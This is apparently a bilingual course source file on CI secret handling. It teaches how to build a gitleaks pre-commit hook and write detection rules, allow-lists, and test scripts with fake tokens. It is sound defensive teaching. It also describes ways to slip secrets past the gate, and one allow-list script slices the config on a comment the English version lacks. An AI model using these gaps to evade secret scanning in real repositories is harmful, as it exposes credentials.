<p><strong>1–2 năm — “Bí mật khai ở cấp step đã đủ cô lập chưa?”</strong> Trả lời mẫu: chưa. Các bước cùng job chung đĩa và chung máy; mã độc có thể đọc tệp hoặc bộ nhớ. Muốn ranh giới thì tách job. <em>Đào sâu:</em> “Runner tự quản thì sao?” Máy không tự làm mới giữa các job, nên còn phải dọn hoặc dùng runner một lần. <em>Lỗi hay gặp:</em> coi tên biến khác nhau là cô lập.</p>
<p><strong>3+ năm — “Thiết kế cách quản bí mật cho đường ống của một đội.”</strong> Trả lời mẫu: bỏ khoá sống lâu bằng OIDC nơi được; phần còn lại tách theo môi trường và theo job, có chủ sở hữu, lịch xoay, kịch bản thu hồi; quét ở máy, ở PR và trên lịch sử; đo thời gian từ lúc phát hiện tới lúc thu hồi. <em>Đào sâu:</em> “Chặn cái gì, chỉ báo cái gì?” <em>Lỗi hay gặp:</em> chỉ kể tên công cụ, không nói ai làm gì khi nó kêu.</p>
<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>01-pham-vi.mjs</code> trên một workflow của repo bạn sở hữu: chép tệp vào <code>chay/dso-2-1-neu-da-hoc/</code> rồi đưa tên tệp làm tham số. Ghi bước nào cầm bí mật mà không cần.</li>
<li>Trong <code>after.yml</code>, chuyển hai dòng của bước <code>coverage</code> xuống cuối job <code>deploy</code>. Đoán trước, rồi chạy <code>02-runner.mjs</code>. Xong thì trả tệp về như cũ.</li>
<li>Trong <code>03-quet-noi-song.mjs</code>, trước dòng <code>const repo</code>, thêm một dòng đặt token viết ngược: <code>row('15. token viết ngược', scan('dir', put('rev', 'r.txt', [...token].reverse().join(''))));</code> rồi chạy lại.</li>
<li>Lập bảng cho dự án của bạn, chỉ ghi <strong>tên</strong> bí mật: cất ở đâu, job nào cần, thu hồi ở đâu. Không dán giá trị vào bảng.</li></ol>
<p><strong>Đạt khi:</strong> ở bước 2, phần <code>after.yml</code> đổi từ “(không có gì)” thành <code>file:deploy_key</code>; ở bước 3, dòng 15 ghi “không thấy”; bảng ở bước 4 không có ô trống ở cột thu hồi.</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Secret (bí mật)</span><span class="v">Giá trị mà ai cầm được thì hành động được thay bạn.</span></div>
<div class="kv"><span class="k">Masking (che log)</span><span class="v">Thay chuỗi đã đăng ký bằng dấu sao trên dòng log, không ở đâu khác.</span></div>
<div class="kv"><span class="k">Scope (phạm vi cấp)</span><span class="v">Bước, job hay cả workflow nhận được một bí mật.</span></div>
<div class="kv"><span class="k">Exfiltration (tuồn dữ liệu ra ngoài)</span><span class="v">Mã gửi dữ liệu tới nơi của người khác.</span></div>
<div class="kv"><span class="k">Revoke (thu hồi)</span><span class="v">Làm khoá hết hiệu lực tại nơi cấp.</span></div>
<div class="kv"><span class="k">Rotation (xoay khoá)</span><span class="v">Cấp khoá mới, chuyển sang dùng nó, thu hồi khoá cũ.</span></div>
<div class="kv"><span class="k">Environment (môi trường triển khai)</span><span class="v">Nhóm cấu hình của GitHub có bí mật riêng và luật bảo vệ.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul>
<li>Một bí mật để lại bản sao ở nhiều chỗ và hầu như không bản nào đòi lại được.</li>
<li>Che log chỉ bảo vệ dòng log; trong mô phỏng, log sạch cả ba lần dù hai lần bí mật đã bị lấy.</li>
<li>Cấp theo step giảm rò rỉ nhưng không phải tường ngăn; ranh giới chắc hơn là job riêng.</li>
<li>Máy quét có điểm mù: chuỗi bị cắt, tệp nén, mật khẩu không theo mẫu.</li>
<li>Khi đã lộ, chỉ thu hồi ở nơi cấp mới làm khoá cũ vô dụng.</li>
<li>Chương 2 đi tiếp: ngăn ở máy, quét lịch sử, chặn lúc đẩy, thu hồi theo kịch bản.</li></ul>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Giới hạn của việc che log, rủi ro khi một action bị chiếm, ghim SHA, người duyệt cho environment.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/workflows-and-actions/deployments-and-environments" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Deployments and environments</span><span class="lc-sub">Bí mật của environment, người duyệt, giới hạn nhánh và tag, gói nào có tính năng nào.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Codecov — thông báo sự cố Bash Uploader (2021)</span><span class="lc-sub">Lời kể của chính Codecov: gì bị gửi đi, khoảng thời gian, khách phải làm gì.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">Tag bị trỏ lại, bí mật hiện trong log, và việc cần làm sau đó.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Lệnh git, dir, stdin, các cờ và cách viết quy tắc.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.2 — pre-commit hooks with gitleaks|||2.2 — Hook pre-commit với gitleaks",
      slug: "dso-2-2-pre-commit",
      type: "LESSON",
      isFreePreview: true,
      description: "Dựng hook pre-commit chặn bí mật bằng gitleaks, viết quy tắc và allow-list có ca thử, rồi dựng cổng CI quét lại vì hook bỏ qua được.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.2 · Stop secrets before the commit</span>
<h2>A hook saves you from slips; only a gate outside your machine catches whoever skipped it</h2>
<p class="lead">This lesson builds a real secret gate for LabFlow: a <strong>pre-commit hook</strong> (a script Git runs right before creating a commit) using gitleaks, your own rules and an allow-list (list of exceptions) in <code>.gitleaks.toml</code>, then a CI gate that scans again. Afterwards you can build both, write test cases for a rule, and name the ways around them.</p>
<h3>What you already know, and where this lesson goes further</h3>
<div class="callout ok"><p>↪ Covered in <a href="/courses/git/learn?lessonSlug=git-12-1-hooks">Git 12.1 — Hooks</a>: a hook is an executable file Git calls at a fixed moment, and a non-zero exit cancels the operation; <code>.git/hooks</code> does not travel with a clone, so teams commit <code>.githooks</code> and set <code>core.hooksPath</code>, or use husky.</p></div>
<p>You have also met gitleaks a few times in this course: <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lesson 0.1</a> (a config file without <code>useDefault</code> switches off every built-in rule), <a href="/courses/devsecops/learn?lessonSlug=dso-1-2-ban-do">lesson 1.2</a> (<code>gitleaks dir</code> differs from scanning commits), <a href="/courses/devsecops/learn?lessonSlug=dso-1-3-canh-bao">lesson 1.3</a> (baseline, <code>gitleaks:allow</code>). Here they become one gate that survives real users.</p>
<p>Two words to keep. The <strong>staging area</strong> or <strong>index</strong> is where <code>git add</code> puts the content of the next commit. <strong>gitleaks</strong> is a program that finds secrets by matching text against a set of <strong>rules</strong> (patterns that recognise each kind of key).</p>
<h3>Three layers, three different jobs</h3>
<p>A hook is patting your pockets before leaving home: cheap and fast, but if you forget, nobody reminds you. CI (<em>Continuous Integration</em>, a server that runs checks when you push code) is airport security: you cannot wave yourself through, but by then the luggage has left your house.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Layer 1 · your machine</span><span class="lz-t">pre-commit hook</span><span class="lz-d">Stops before the commit exists. The secret has gone nowhere. Can be skipped.</span></div>
<div class="lz-step"><span class="lz-k">Layer 2 · at push</span><span class="lz-t">Push protection</span><span class="lz-d">The Git platform refuses the push. Lesson 2.4.</span></div>
<div class="lz-step"><span class="lz-k">Layer 3 · CI on the PR</span><span class="lz-t">Scan the commits again</span><span class="lz-d">Blocks the merge. The secret is already on the server, so red means revoke.</span></div></div>
<p>The last box is the one people misread. With a lint error, a red CI means fix and push again. With a secret, a red CI means the value has left your machine: revoke first, clean up later (<a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>). Only layer 1 prevents it at the source.</p>
<h3>A plain Git hook: short, and it blocks even when broken</h3>
<p>You need Node 22.18 or newer, Git, gitleaks, shellcheck and actionlint (install them as in the <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab setup lesson</a>; on Windows use WSL, which is Linux running inside Windows). Create a working folder:</p>
<pre><code class="language-bash">mkdir -p dso22/chay/dso-2-2-pre-commit dso22/tmp
cd dso22
npm init -y
npm i js-yaml@4
gitleaks version</code></pre>
<p>Save every file of this lesson into <code>chay/dso-2-2-pre-commit/</code> under the same name, and always run commands from <code>dso22</code>. Outputs come from the authoring machine (macOS arm64, Node 26.8.1, gitleaks 8.30.1, git 2.51.1); the labels printed by the scripts are in Vietnamese (CHẶN = blocked, lọt / cho qua = passed, xanh = green, ĐỎ = red, ĐÚNG = as expected, SAI = not as expected). Every token and password is <strong>fake</strong> and generated at run time.</p>
<p>The first file is called <code>pre-commit</code> (no extension). This is the hook:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# .githooks/pre-commit — inspect only what was git added; block if gitleaks breaks too.
set -u
if ! command -v gitleaks &gt;/dev/null 2&gt;&amp;1; then
  echo "pre-commit: gitleaks is not installed, commit blocked" &gt;&amp;2
  exit 1
fi
gitleaks git --pre-commit --staged --redact --verbose --no-banner --no-color --log-level warn --exit-code 7
code=$?
case "$code" in
  0) exit 0 ;;
  7) echo "pre-commit: secret found in staged changes, commit blocked" &gt;&amp;2 ;;
  *) echo "pre-commit: gitleaks failed (exit $code), commit blocked" &gt;&amp;2 ;;
esac
exit 1</code></pre>
<p>Flag by flag. <code>git --pre-commit --staged</code>: inspect only what was <code>git add</code>ed. <code>--redact</code>: mask secret values when printing, so the terminal and logs do not become new copies. <code>--exit-code 7</code>: change the exit code used for findings. According to the README, code 1 by default means both “leaks” and “error”; separating them lets the message say what really happened. Every non-zero code blocks: that is <strong>fail closed</strong>.</p>
<p>Next is <code>lib.mjs</code>, shared by the demos: it creates temporary Git repos, generates fake secrets and calls the real <code>git</code> and <code>gitleaks</code>.</p>
<pre><code class="language-javascript">// Shared helpers: temp git repos in tmp/, FAKE secrets made at run time, real git and gitleaks.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

export const here = path.dirname(fileURLToPath(import.meta.url));
const ABC = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
export const rand = (n) =&gt; Array.from({ length: n }, () =&gt; ABC[crypto.randomInt(ABC.length)]).join('');
export const fakeToken = () =&gt; 'gh' + 'p_' + rand(36);
export const dbUrl = (password) =&gt; &#96;DATABASE_URL=postgresql://labflow:&#36;{password}@db:5432/labflow&#92;n&#96;;

// Ignore your own git config so results match on every machine
const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const run = (cwd, cmd, ...args) =&gt; spawnSync(cmd, args, { cwd, env, encoding: 'utf8' });

export function repo(name) {
  const dir = path.resolve('tmp', name);
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const git = (...a) =&gt; run(dir, 'git', ...a);
  const write = (file, text) =&gt; {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), text);
  };
  const commit = (message, ...flags) =&gt; { git('add', '-A'); return git('commit', '-qm', message, ...flags); };
  const head = () =&gt; git('rev-parse', 'HEAD').stdout.trim();
  git('init', '-q', '-b', 'main');
  return { dir, git, write, commit, head };
}

// REAL gitleaks. Exit: 0 = nothing, 7 = found (thanks to --exit-code 7), anything else = broken
export function leaks(dir, args) {
  const r = run(dir, 'gitleaks', ...args, '--redact', '--no-banner', '--exit-code', '7',
    '--log-level', 'error', '--report-format', 'json', '--report-path', '-');
  if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks exit &#36;{r.status}: &#36;{r.stderr}&#96;);
  return JSON.parse(r.stdout || '[]');
}</code></pre>
<p>Also save <code>gitleaks.toml</code> from the “Your own rule” section below, because the first demo reads it. Then <code>01-hook.mjs</code>:</p>
<pre><code class="language-javascript">// Real hook, real git, real gitleaks. Run: node chay/dso-2-2-pre-commit/01-hook.mjs
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken } from './lib.mjs';

const r = repo('dso22-hook');
r.write('.githooks/pre-commit', fs.readFileSync(path.join(here, 'pre-commit'), 'utf8'));
fs.chmodSync(path.join(r.dir, '.githooks/pre-commit'), 0o755);
r.write('.gitleaks.toml', fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8'));
r.write('src/config.js', 'export const token = process.env.GITHUB_TOKEN;&#92;n');
r.commit('chore: init');
r.git('config', 'core.hooksPath', '.githooks'); // every clone has to run this line once

const attempt = (label, ...args) =&gt; {
  const c = r.git('commit', ...args);
  console.log(&#96;== &#36;{label}&#96;);
  const text = (c.stdout + c.stderr).split('&#92;n').filter((l) =&gt; /^(RuleID|File|Line|Secret|pre-commit)/.test(l));
  for (const l of text) console.log('   ' + l.replace(/&#92;x1b&#92;[[0-9;]*m/g, ''));
  console.log(&#96;   git commit exit &#36;{c.status}&#96;);
};

r.write('src/config.js', &#96;export const token = '&#36;{fakeToken()}';&#92;n&#96;);
r.git('add', 'src/config.js');
attempt('1. token đã git add', '-qm', 'feat: call api');

// Fix the file on disk but FORGET git add: the index still has the token
r.write('src/config.js', 'export const token = process.env.GITHUB_TOKEN;&#92;n');
attempt('2. đã sửa tệp, chưa git add lại', '-qm', 'feat: call api');

r.git('add', 'src/config.js');
r.write('src/note.js', 'export const room = "LAB-201";&#92;n');
r.git('add', 'src/note.js');
r.write('scratch.env', &#96;TOKEN=&#36;{fakeToken()}&#92;n&#96;); // has a token but is NOT added
attempt('3. đã add bản sạch; còn một tệp chứa token chưa add', '-qm', 'feat: note');

r.write('src/config.js', &#96;export const token = '&#36;{fakeToken()}';&#92;n&#96;);
attempt('4. git commit -am (tự add tệp đã theo dõi)', '-am', 'wip');

const gone = run(r.dir, '/usr/bin/env', 'PATH=/usr/bin:/bin', 'git', 'commit', '-qam', 'wip');
console.log('== 5. máy không có gitleaks trong PATH');
console.log('   ' + gone.stderr.trim());
console.log(&#96;   git commit exit &#36;{gone.status}&#96;);</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/01-hook.mjs</code></pre>
<div class="out">== 1. token đã git add
   Secret:      REDACTED
   RuleID:      github-pat
   File:        src/config.js
   Line:        1
   pre-commit: secret found in staged changes, commit blocked
   git commit exit 1
== 2. đã sửa tệp, chưa git add lại
   Secret:      REDACTED
   RuleID:      github-pat
   File:        src/config.js
   Line:        1
   pre-commit: secret found in staged changes, commit blocked
   git commit exit 1
== 3. đã add bản sạch; còn một tệp chứa token chưa add
   git commit exit 0
== 4. git commit -am (tự add tệp đã theo dõi)
   Secret:      REDACTED
   RuleID:      github-pat
   File:        src/config.js
   Line:        1
   pre-commit: secret found in staged changes, commit blocked
   git commit exit 1
== 5. máy không có gitleaks trong PATH
   pre-commit: gitleaks is not installed, commit blocked
   git commit exit 1</div>
<p>Case 2 deserves a pause. You fixed the file on disk but forgot <code>git add</code>: the index still holds the version with the token, and the commit is taken from the index. The hook is right to keep blocking. Case 3 is the other side: a file with a token that was never added gets no complaint, because it is not going into the commit. The hook guards the <em>commit</em>, not your disk. Case 5 hides gitleaks by narrowing <code>PATH</code> (the folders searched for commands) to <code>/usr/bin:/bin</code>; if yours is installed right there, this case will differ.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — “if gitleaks is missing, let the hook pass so it is less annoying”.</strong> Writing <code>command -v gitleaks || exit 0</code> makes every new machine green. The newcomer believes they are protected. Fix: when the tool is missing, block and print what to install (case 5).</p></div>
<h3>The pre-commit framework: declared in YAML, with pinned versions</h3>
<p>The <strong>pre-commit framework</strong> is a tool written in Python that shares its name with the hook. Instead of writing a script, you list hooks in <code>.pre-commit-config.yaml</code>; the framework fetches the exact version of each and runs them. Think of it as <code>package.json</code> for hooks. <strong>YAML</strong> is a configuration format based on indentation.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">.pre-commit-config.yaml</span><span class="lz-v">Committed to the repo: which hooks, from which repository, at which <code>rev</code> (version).</span></div>
<div class="lz-layer"><span class="lz-k">pre-commit install</span><span class="lz-v">Each person runs it once per clone: it writes <code>.git/hooks/pre-commit</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Cache</span><span class="lz-v">Each hook’s environment is built under <code>~/.cache/pre-commit</code> (default) and reused.</span></div>
<div class="lz-layer"><span class="lz-k">At git commit</span><span class="lz-v">The framework stashes unstaged changes, runs hooks on what is staged, then restores them.</span></div></div>
<p>The file for LabFlow (saved as <code>pre-commit-config.yaml</code> in the lesson folder; in a real repo name it <code>.pre-commit-config.yaml</code> at the root):</p>
<pre><code class="language-yaml"># Name it .pre-commit-config.yaml at the repo root
minimum_pre_commit_version: '4.4.0'
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: 83d9cd684c87d95d656c1458ef04895a7f1cbd8e # frozen: v8.30.1
    hooks:
      - id: gitleaks
  - repo: local
    hooks:
      - id: shellcheck
        name: shellcheck
        entry: shellcheck
        language: unsupported
        types: [shell]</code></pre>
<p>Three things to understand:</p>
<ul>
<li><code>rev</code> is the <strong>SHA</strong> (the 40-character hash of exactly one commit) of tag <code>v8.30.1</code>, with the version in a comment. A tag (version label) can be moved, a SHA cannot. <code>pre-commit autoupdate --freeze</code> writes this form when upgrading. The framework docs say a branch name as <code>rev</code> is not supported.</li>
<li><code>id: gitleaks</code> is a hook declared by the gitleaks repository itself. In v8.30.1 its command is <code>gitleaks git --pre-commit --redact --staged --verbose</code>, with <code>pass_filenames: false</code>: the framework does <em>not</em> hand it a file list. It reads <code>.gitleaks.toml</code> at the repo root on its own.</li>
<li><code>repo: local</code> is a hook using a tool already installed on the machine. <code>language: unsupported</code> means the framework builds no environment for it; before 4.4.0 this value was called <code>system</code>, hence <code>minimum_pre_commit_version</code>.</li></ul>
<pre><code class="language-bash">pipx install pre-commit              # the official page says: pip install pre-commit
pre-commit install                   # once per clone
pre-commit run --all-files           # pass every file to hooks that DO take a file list
#  NOTE: --all-files does NOT make the gitleaks hook scan the repo, it still reads only what is added
#  to scan current files:  gitleaks dir .
#  to scan history:        gitleaks git .   (merge commits: see "The CI gate")
pre-commit autoupdate --freeze       # upgrade rev, keep the SHA form
SKIP=gitleaks git commit -m "wip"    # skip EXACTLY one hook</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no pre-commit) — on your machine you should see:</strong> after <code>install</code>, a file <code>.git/hooks/pre-commit</code> exists; the first run is clearly slower because the hook environment is fetched and built; committing a fake token makes the <code>gitleaks</code> hook fail and no commit is created. <strong>Done when</strong> you see all three. The gitleaks command this hook calls was run for real in the demos here. The statement about <code>--all-files</code> follows from the hook declaration and from running that same command with an empty staging area (“The CI gate”, demo <code>09-pham-vi.mjs</code>); it was not run through the framework.</p></div>
<p>Two places beginners stumble:</p>
<ul>
<li><strong>The repo already uses husky.</strong> husky sets <code>core.hooksPath</code>. According to the framework’s source (read on 8 December 2026), <code>pre-commit install</code> then refuses with <code>Cowardly refusing to install hooks with &#96;core.hooksPath&#96; set.</code> Pick one: keep husky and call gitleaks from <code>.husky/pre-commit</code> (fits a Node project), or drop husky and use the framework (fits a multi-language repo such as LabFlow with Java and JavaScript).</li>
<li><strong>Re-running the gitleaks hook in CI.</strong> The hook command has <code>--staged</code>. In CI everything is already committed and the staging area is empty, so it scans 0 bytes and reports green. <code>pre-commit run --all-files</code> does <em>not</em> change that, because this hook takes no file list. To scan current files call <code>gitleaks dir .</code>; to scan history call <code>gitleaks git</code> (see “The CI gate”). The first column of the table there shows the hook command green on every PR.</li></ul>
<h3>Your own rule in .gitleaks.toml</h3>
<p><a href="/courses/devsecops/learn?lessonSlug=dso-2-1-neu-da-hoc">Lesson 2.1</a> showed the default rules missing a password inside <code>DATABASE_URL</code>. It follows no vendor’s pattern, so the project must teach the scanner itself. <strong>TOML</strong> is a configuration format of <code>key = value</code> lines grouped in blocks. Save this as <code>gitleaks.toml</code> in the lesson folder; in a real repo it is <code>.gitleaks.toml</code>:</p>
<pre><code class="language-text">title = "LabFlow secret rules"

# Keep every default rule, then add the project rule
[extend]
useDefault = true

[[rules]]
id = "labflow-db-url"
description = "Password inside a database or Redis connection URL"
regex = '''(?i)&#92;b(?:postgres(?:ql)?|mysql|mongodb(?:&#92;+srv)?|rediss?)://[^&#92;s:/@'"]*:([^&#92;s@'"]{6,})@[^&#92;s'"]+'''
secretGroup = 1
keywords = ["postgres", "mysql", "mongodb", "redis"]

  # Placeholders are not passwords
  [[rules.allowlists]]
  description = "placeholders"
  regexTarget = "secret"
  regexes = ['''^&#92;$&#92;{[A-Z_]+&#92;}$''', '''^&lt;[^&gt;]+&gt;$''', '''^CHANGE_ME$''']

# Narrow exception: this rule, this folder AND this fake value
[[allowlists]]
description = "fake password of the throwaway test database (owner: backend, review 2027-03)"
targetRules = ["labflow-db-url"]
condition = "AND"
paths = ['''^test/fixtures/''']
regexTarget = "secret"
regexes = ['''^fixture-only-password$''']</code></pre>
<table><thead><tr><th>Line</th><th>Meaning</th></tr></thead><tbody>
<tr><td><code>[extend] useDefault = true</code></td><td>Keep the built-in rules; the rule below is added to them.</td></tr>
<tr><td><code>regex</code></td><td><strong>Regular expression</strong>: a pattern describing the text to find. Here: <code>scheme://user:PASSWORD@host</code>.</td></tr>
<tr><td><code>secretGroup = 1</code></td><td>The secret is the first capture group, the password alone. So <code>--redact</code> masks it and allow-lists compare against it.</td></tr>
<tr><td><code>keywords</code></td><td>Cheap pre-filter: text containing none of them skips the regex.</td></tr>
<tr><td><code>[[rules.allowlists]]</code></td><td>Exceptions for this rule only: <code>&#36;{DB_PASSWORD}</code>, <code>&lt;password&gt;</code>, <code>CHANGE_ME</code> are placeholders, not passwords.</td></tr></tbody></table>
<div class="callout danger"><p><strong><code>useDefault = true</code> also brings in the default ignore list.</strong> You get the built-in rules and, with them, their path allow-list. In 8.30.1 gitleaks does <em>not inspect</em> files matching it, not even with your own rule. So a green gate does <strong>not</strong> mean every file was inspected. Full list: <a href="https://github.com/gitleaks/gitleaks/blob/v8.30.1/config/gitleaks.toml" target="_blank" rel="noopener">config/gitleaks.toml in the gitleaks repository</a>.</p></div>
<table><thead><tr><th>Skipped group (excerpt)</th><th>Examples</th></tr></thead><tbody>
<tr><td>Lock files (pinned package versions)</td><td><code>package-lock.json</code>, <code>yarn.lock</code>, <code>pnpm-lock.yaml</code>, <code>poetry.lock</code></td></tr>
<tr><td>Libraries copied into the project</td><td><code>node_modules/</code>, <code>bower_components/</code>, some paths under <code>vendor/</code></td></tr>
<tr><td>Some binary and document files</td><td>images, fonts, <code>.pdf</code>, <code>.docx</code>, <code>.xlsx</code>, <code>.exe</code></td></tr>
<tr><td>The gitleaks config itself</td><td>paths containing <code>gitleaks.toml</code>, including <code>.gitleaks.toml</code></td></tr></tbody></table>
<p>Example: someone runs <code>git add -f node_modules/x/db.env</code> by mistake, or a private registry token sits in a URL inside <code>package-lock.json</code>. Both the hook and <code>ci-scan.sh</code> stay silent (demo <code>09-pham-vi.mjs</code> in “The CI gate” runs this for real). Defence: do not commit <code>node_modules</code>; have reviewers read changes to those paths carefully; never paste a secret as an example into the gitleaks config. If you must inspect them, you have to keep your own full copy of the config with those lines removed instead of <code>useDefault</code>, and update it yourself on upgrades (not tried in this lesson).</p>
<p>A rule is code, so it needs tests. Each case states whether it should be blocked or allowed. <code>02-quy-tac.mjs</code>:</p>
<pre><code class="language-javascript">// "Unit tests" for the rule: one case per line with an expectation. Scans like the hook (--staged).
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, rand, dbUrl, leaks } from './lib.mjs';

const config = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const url = (u) =&gt; &#96;URL=&#36;{u}&#92;n&#96;;
const cases = [
  ['mật khẩu Postgres ngẫu nhiên', 'src/.env.prod', dbUrl(rand(16)), true],
  ['Redis không có tên người dùng', 'src/redis.env', url(&#96;redis://:&#36;{rand(16)}@cache:6379&#96;), true],
  ['chỗ điền &#36;{DB_PASSWORD}', 'compose.yml', dbUrl('&#36;{DB_PASSWORD}'), false],
  ['chỗ điền &lt;password&gt;', 'README.md', dbUrl('&lt;password&gt;'), false],
  ['chỗ điền CHANGE_ME', '.env.example', dbUrl('CHANGE_ME'), false],
  ['mật khẩu giả, đúng trong test/fixtures/', 'test/fixtures/db.env', dbUrl('fixture-only-password'), false],
  ['mật khẩu giả đó, nhưng nằm ở src/', 'src/db.env', dbUrl('fixture-only-password'), true],
  ['mật khẩu lạ nằm trong test/fixtures/', 'test/fixtures/db.env', dbUrl(rand(16)), true],
  ['mật khẩu 5 ký tự', 'src/db.env', dbUrl('abc12'), true],
];

const r = repo('dso22-rules');
r.write('.gitleaks.toml', config);
r.commit('config');
let wrong = 0;
for (const [label, file, text, expected] of cases) {
  r.write(file, text);
  r.git('add', '-f', file);
  const found = leaks(r.dir, ['git', '--pre-commit', '--staged']).map((f) =&gt; f.RuleID);
  const ok = (found.length &gt; 0) === expected;
  if (!ok) wrong++;
  console.log(&#96;&#36;{ok ? 'ĐÚNG' : 'SAI '}  &#36;{label.padEnd(42)} muốn &#36;{expected ? 'CHẶN' : 'cho qua'} → &#36;{found.length ? 'CHẶN (' + found.join(',') + ')' : 'cho qua'}&#96;);
  r.git('rm', '-q', '--cached', file);
  fs.rmSync(path.join(r.dir, file));
}
console.log(&#96;&#36;{cases.length - wrong}/&#36;{cases.length} ca đúng kỳ vọng&#96;);</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/02-quy-tac.mjs</code></pre>
<div class="out">ĐÚNG  mật khẩu Postgres ngẫu nhiên               muốn CHẶN → CHẶN (labflow-db-url)
ĐÚNG  Redis không có tên người dùng              muốn CHẶN → CHẶN (labflow-db-url)
ĐÚNG  chỗ điền &#36;{DB_PASSWORD}                    muốn cho qua → cho qua
ĐÚNG  chỗ điền &lt;password&gt;                        muốn cho qua → cho qua
ĐÚNG  chỗ điền CHANGE_ME                         muốn cho qua → cho qua
ĐÚNG  mật khẩu giả, đúng trong test/fixtures/    muốn cho qua → cho qua
ĐÚNG  mật khẩu giả đó, nhưng nằm ở src/          muốn CHẶN → CHẶN (labflow-db-url)
ĐÚNG  mật khẩu lạ nằm trong test/fixtures/       muốn CHẶN → CHẶN (labflow-db-url)
SAI   mật khẩu 5 ký tự                           muốn CHẶN → cho qua
8/9 ca đúng kỳ vọng</div>
<p>The <code>SAI</code> line is left there on purpose. The rule requires passwords of at least 6 characters (<code>{6,}</code>) to reduce noise, and the price is that a 5-character password slips through. Every rule sits between two errors: a <strong>false positive</strong> (it rings with nothing there, like a fire alarm set off by toast) and a <strong>false negative</strong> (something is there and it stays silent). With test cases you <em>know</em> what you chose.</p>
<p>gitleaks also lets you set <code>entropy</code> (how random a string looks; the more random, the higher the score) to ignore tame strings. Be careful with human-chosen passwords: a weak one has low entropy and still opens the database. That is why the file above does not set it.</p>
<h3>Allow-lists: narrow, justified, dated</h3>
<p>An <strong>allow-list</strong> is like a list of people exempt from the gate check. Write “everyone coming through the side door” and intruders use the side door. Write “An, badge number such-and-such, until the end of March” and it is fine. Same four files, three ways of writing the exception:</p>
<ul>
<li>(a) <code>test/fixtures/db.env</code>: the fake password of the test database. <strong>Only this file</strong> deserves to pass.</li>
<li>(b) <code>test/fixtures/real.env</code>: an unknown password that slipped into the test folder.</li>
<li>(c) <code>src/db.env</code>: the fake password copied into production code.</li>
<li>(d) <code>test/fixtures/ci.env</code>: a (fake) GitHub token in the test folder.</li></ul>
<pre><code class="language-javascript">// Allow-list variants on the SAME four files. Only file (a) deserves to pass.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, rand, dbUrl, fakeToken, leaks } from './lib.mjs';

const full = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const base = full.slice(0, full.indexOf('# Ngoại lệ hẹp'));
const variants = {
  'A. chỉ theo thư mục': &#96;[[allowlists]]&#92;npaths = ['''^test/''']&#92;n&#96;,
  'B. thư mục + giá trị, quên condition': &#96;[[allowlists]]&#92;ntargetRules = ["labflow-db-url"]&#92;npaths = ['''^test/fixtures/''']&#92;nregexes = ['''^fixture-only-password$''']&#92;n&#96;,
  'C. thư mục VÀ giá trị (condition AND)': full.slice(full.indexOf('# Ngoại lệ hẹp')),
};
const files = [
  ['a', 'test/fixtures/db.env', dbUrl('fixture-only-password')],
  ['b', 'test/fixtures/real.env', dbUrl(rand(16))],
  ['c', 'src/db.env', dbUrl('fixture-only-password')],
  ['d', 'test/fixtures/ci.env', &#96;TOKEN=&#36;{fakeToken()}&#92;n&#96;],
];

console.log('tệp bị chặn?                            ' + files.map(([k]) =&gt; &#96;(&#36;{k})&#96;.padEnd(9)).join(''));
for (const [name, block] of [['0. không có ngoại lệ', ''], ...Object.entries(variants)]) {
  const r = repo('dso22-allow');
  r.write('.gitleaks.toml', base + block);
  r.commit('config');
  for (const [, file, text] of files) r.write(file, text);
